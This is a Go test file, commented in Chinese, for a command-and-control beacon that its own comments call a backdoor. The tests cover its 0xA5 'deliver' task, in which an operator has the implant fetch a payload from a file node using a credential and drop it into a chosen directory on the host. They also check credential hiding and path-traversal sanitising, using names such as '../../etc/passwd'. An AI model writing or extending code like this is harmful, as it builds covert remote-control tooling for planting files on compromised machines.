package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"xuantong/tcpproto"
)

// TestParseDeliverSegments 校验 0xA5 四段的解析与段数不足时的可读报错。
func TestParseDeliverSegments(t *testing.T) {
	d, err := tcpproto.ParseDeliver("10.0.0.1:27003|00112233445566778899aabbccddeeff|a.exe|C:\\temp\\")
	if err != nil {
		t.Fatalf("合法内容不应解析失败：%v", err)
	}
	if d.Server != "10.0.0.1:27003" || d.Filename != "a.exe" || d.TargetDir != "C:\\temp\\" {
		t.Fatalf("解析结果不符：%+v", d)
	}
	if d.Credential != "00112233445566778899aabbccddeeff" {
		t.Fatalf("凭据段解析错误：%q", d.Credential)
	}
	// 目标目录里含分隔符时要保留第 4 段剩余全部（SplitN 4），不能把路径切碎。
	d2, err := tcpproto.ParseDeliver("h|cred|f|/a/b|c")
	if err != nil {
		t.Fatalf("第 4 段应保留剩余全部：%v", err)
	}
	if d2.TargetDir != "/a/b|c" {
		t.Fatalf("第 4 段未保留剩余内容：%q", d2.TargetDir)
	}
	if _, err := tcpproto.ParseDeliver("h|cred|f"); err == nil {
		t.Fatal("段数不足应报错")
	}
}

// TestSafeDeliverNameRejectsTraversal 守住「落地名不能把文件写出目标目录」。
//
// 落地名来自任务内容（由 master 按操作员输入组装）。若直接拼接路径，
// `../../etc/cron.d/pwn` 这类名字就能覆盖系统文件。这里必须只取基名。
func TestSafeDeliverNameRejectsTraversal(t *testing.T) {
	// 这些名字清洗后都必须是「安全基名」，不得含目录成分。
	cases := map[string]string{
		"../../etc/passwd":             "passwd",
		`..\..\windows\system32\x.dll`: "x.dll",
		"/etc/shadow":                  "shadow",
		`C:\temp\evil.exe`:             "evil.exe",
		"normal.txt":                   "normal.txt",
	}
	for in, want := range cases {
		got, err := safeDeliverName(in)
		if err != nil {
			t.Errorf("safeDeliverName(%q) 报错：%v", in, err)
			continue
		}
		if got != want {
			t.Errorf("safeDeliverName(%q) = %q，应为 %q", in, got, want)
		}
		if strings.ContainsAny(got, `/\`) {
			t.Errorf("safeDeliverName(%q) 的结果仍含路径分隔符：%q", in, got)
		}
	}
	// 空名与「只有 . / ..」必须拒绝：它们指向目录本身，写进去会失败或有歧义。
	for _, bad := range []string{"", "   ", ".", "..", "/", `\`} {
		if _, err := safeDeliverName(bad); err == nil {
			t.Errorf("safeDeliverName(%q) 应被拒绝", bad)
		}
	}
}

// TestExecuteDeliverMissingRouteReportsUnsupported 校验未配置路由时的口径。
//
// 路由是接入配置而不是任务内容。缺路由意味着这个后门实例不具备投递能力，
// 应回「不支持该功能」而不是「执行失败」——后者会让操作员去查文件节点。
func TestExecuteDeliverMissingRouteReportsUnsupported(t *testing.T) {
	b := newTestBeacon(t) // 配置里没有 file_node.plugin_route
	res := b.execute(tcpproto.Task{
		ID: "t", Type: "0xA5", Token: 7,
		Content: []byte("10.0.0.1:27003|00112233445566778899aabbccddeeff|f.bin|/tmp"),
	})
	if res.Status != tcpproto.StatusUnsupported {
		t.Fatalf("缺路由应回 unsupported，实得状态 %d：%s", res.Status, res.Output)
	}
	if !strings.Contains(string(res.Output), "plugin_route") {
		t.Fatalf("错误信息应指出配置项：%s", res.Output)
	}
	if res.Token != 7 {
		t.Fatalf("结果必须回带原令牌：%d", res.Token)
	}
}

// TestExecuteDeliverRejectsBadContent 校验内容非法时给出业务失败而非崩溃。
func TestExecuteDeliverRejectsBadContent(t *testing.T) {
	b := newTestBeacon(t)
	for _, content := range []string{"", "only|two", "h|cred|f"} {
		res := b.execute(tcpproto.Task{ID: "t", Type: "0xA5", Token: 1, Content: []byte(content)})
		if res.Status == tcpproto.StatusOK {
			t.Fatalf("非法内容 %q 不应报成功", content)
		}
		if len(res.Output) == 0 {
			t.Fatalf("非法内容 %q 应给出可读原因", content)
		}
		// 凭据段若出现，不得原样回显（这里内容里没有合格凭据，重点是不 panic）。
	}
}

// TestDeliverWritesFile 端到端校验落盘：用本机假文件节点，跑真实取件链。
//
// 这条测试覆盖的是「拉取 → 落盘 → 回报」整条链路，而不是单独的解析函数：
// 报路径、算字节数、校验目标目录这些语义只有真跑一遍才看得出来。
func TestDeliverWritesFile(t *testing.T) {
	payload := []byte("hello-deliver-payload-0123456789")
	node := startFakeFileNode(t, payload)

	targetDir := t.TempDir()
	b := newTestBeacon(t)
	b.cfg.FileNode.PluginRoute = "/r/abc" // 与假节点校验的路由一致
	content := node.ln.Addr().String() + "|" + node.cred + "|delivered.bin|" + targetDir
	res := b.execute(tcpproto.Task{ID: "t", Type: "0xA5", Token: 3, Content: []byte(content)})
	if res.Status != tcpproto.StatusOK {
		t.Fatalf("投递应成功，实得状态 %d：%s", res.Status, res.Output)
	}
	got, err := os.ReadFile(filepath.Join(targetDir, "delivered.bin"))
	if err != nil {
		t.Fatalf("文件未落盘：%v", err)
	}
	if string(got) != string(payload) {
		t.Fatalf("落盘内容不符：%q", got)
	}
	out := string(res.Output)
	if !strings.Contains(out, "delivered.bin") {
		t.Fatalf("回执应含落地路径：%s", out)
	}
	// 凭据绝不能出现在回执里。
	if strings.Contains(out, node.cred) {
		t.Fatalf("回执泄漏凭据：%s", out)
	}
}
